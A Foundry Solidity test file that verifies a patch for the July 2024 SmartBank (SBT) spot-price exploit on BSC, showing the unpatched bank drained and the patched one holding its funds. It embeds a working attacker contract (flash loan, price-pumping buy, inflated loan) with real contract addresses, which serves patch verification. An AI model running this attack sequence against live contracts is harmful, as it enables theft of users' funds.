// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SmartBank (SBT) spot-price exploit (BSC, July 2024).
//
// The fix (patch/fix.diff): a new private SBT_Price_Snap() records SBT_Price() once per
// block, at the first buy or swap and before that trade moves the bank's balances.
// Loan_Get() sizes its collateral, and the stake functions size their USDT profit, with
// that snapshot instead of the live USDT/SBT balance ratio. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/Smart_Bank.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-07-SBT_exp --match-path test/SBT_patch.sol -vv

interface ISbtToken {
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface ISmartBank {
    function _Start() external;
    function Buy_SBT(uint256 _SBT_) external;
    function Loan_Get(uint256 USDT_) external;
    function Loan_Pay() external;
    function Calculate_SBT_For_Loan(uint256 USDT_) external view returns (uint256);
    function SBT_Price_1000() external view returns (uint256);
}

interface IFlashPool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

ISbtToken constant USDT = ISbtToken(0x55d398326f99059fF775485246999027B3197955); // the PoC's "BUSD"
ISbtToken constant SBT = ISbtToken(0x94441698165fB7e132e207800B3eA57E34c93a72);
ISmartBank constant BANK = ISmartBank(0x2b45DD1d909c01aAd96fa6b67108D691B432f351);
IFlashPool constant POOL = IFlashPool(0x36696169C63e42cd08ce11f5deeBbCeBae652050);

/// The DeFiHackLabs attack from test/SBT_exp.sol (same calls, same constants), moved into
/// its own contract so it can run against both versions.
contract SBTAttacker {
    function run() external {
        POOL.flash(address(this), 1_950_000 ether, 0, "0x123");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        USDT.approve(address(BANK), type(uint256).max);
        USDT.transfer(address(BANK), 950_000 ether);
        SBT.approve(address(BANK), type(uint256).max);
        BANK._Start();
        BANK.Buy_SBT(20_000_000);
        BANK.Loan_Get(1_966_930);
        USDT.transfer(address(POOL), 1_950_000 ether + fee0);
    }
}

contract SBTPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x2b45dd1d909c01aad96fa6b67108d691b432f351.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 40_378_160 - 1);
        vm.label(address(BANK), "Smart_Bank");
        vm.label(address(USDT), "USDT");
        vm.label(address(SBT), "SBT");
    }

    function _applyPatch() internal {
        vm.etch(address(BANK), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Trading is off at the fork block; set `Start` (slot 0, lowest byte, packed with `Lock`)
    /// so honest users can trade without the 1,000,000 USDT donation the attacker used.
    function _startTrading() internal {
        bytes32 slot0 = vm.load(address(BANK), bytes32(0));
        vm.store(address(BANK), bytes32(0), slot0 | bytes32(uint256(1)));
    }

    /// Control: the unpatched bank is drained by the same attack at the same block.
    function test_vulnerable_exploitDrainsBank() public {
        uint256 bankBefore = USDT.balanceOf(address(BANK));
        SBTAttacker attacker = new SBTAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: bank USDT before", bankBefore, 18);
        emit log_named_decimal_uint("vulnerable: bank USDT after", USDT.balanceOf(address(BANK)), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit (USDT)", profit, 18);
        assertGt(profit, 56_000 ether, "vulnerable bank should be drained");
        assertLt(USDT.balanceOf(address(BANK)), 100 ether, "bank USDT reserve gone");
    }

    /// The patched bank: the loan is valued at the pre-buy price, the collateral pull
    /// reverts, the flash loan unwinds and the bank keeps its USDT and SBT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 bankUsdtBefore = USDT.balanceOf(address(BANK));
        uint256 bankSbtBefore = SBT.balanceOf(address(BANK));
        SBTAttacker attacker = new SBTAttacker();

        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: bank USDT before", bankUsdtBefore, 18);
        emit log_named_decimal_uint("patched: bank USDT after", USDT.balanceOf(address(BANK)), 18);
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        assertEq(USDT.balanceOf(address(BANK)), bankUsdtBefore, "bank keeps its USDT");
        assertEq(SBT.balanceOf(address(BANK)), bankSbtBefore, "bank keeps its SBT");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Honest flow on the patched bank: buy SBT, borrow USDT in a later block at the
    /// live quote, repay with 10% interest and get the collateral back.
    function test_patched_buyLoanRepayStillWork() public {
        _applyPatch();
        _startTrading();
        address alice = makeAddr("alice");
        deal(address(USDT), alice, 1_000 ether);
        vm.startPrank(alice);
        USDT.approve(address(BANK), type(uint256).max);
        SBT.approve(address(BANK), type(uint256).max);

        BANK.Buy_SBT(100_000);
        assertEq(SBT.balanceOf(alice), 100_000 ether, "bought 100,000 SBT");

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        uint256 quote = BANK.Calculate_SBT_For_Loan(100); // the bank's own collateral quote
        uint256 usdtBefore = USDT.balanceOf(alice);
        BANK.Loan_Get(100);
        assertEq(USDT.balanceOf(alice), usdtBefore + 100 ether, "received the 100 USDT loan");
        assertEq(SBT.balanceOf(alice), 100_000 ether - quote * 1e18, "collateral = the live quote");
        emit log_named_uint("patched: collateral for a 100 USDT loan (SBT)", quote);

        BANK.Loan_Pay();
        assertEq(USDT.balanceOf(alice), usdtBefore - 10 ether, "repaid 110 USDT");
        assertEq(SBT.balanceOf(alice), 100_000 ether, "collateral returned");
        vm.stopPrank();
    }

    /// A loan in the same block as a big buy is valued at the price from before the buy,
    /// not at the price the buy produced.
    function test_patched_sameBlockLoanUsesPreTradePrice() public {
        _applyPatch();
        _startTrading();
        address bob = makeAddr("bob");
        deal(address(USDT), bob, 100_000 ether);
        vm.startPrank(bob);
        USDT.approve(address(BANK), type(uint256).max);
        SBT.approve(address(BANK), type(uint256).max);

        uint256 quoteBefore = BANK.Calculate_SBT_For_Loan(100);
        BANK.Buy_SBT(10_000_000); // ~27,360 USDT: the live price roughly doubles
        uint256 quoteAfter = BANK.Calculate_SBT_For_Loan(100);
        assertLt(quoteAfter * 3, quoteBefore * 2, "the buy moved the live price a lot");

        uint256 sbtBefore = SBT.balanceOf(bob);
        BANK.Loan_Get(100);
        assertEq(sbtBefore - SBT.balanceOf(bob), quoteBefore * 1e18, "collateral sized at the pre-buy price");
        emit log_named_uint("patched: collateral quote before the buy (SBT)", quoteBefore);
        emit log_named_uint("patched: live quote after the buy (SBT)", quoteAfter);
        vm.stopPrank();
    }
}
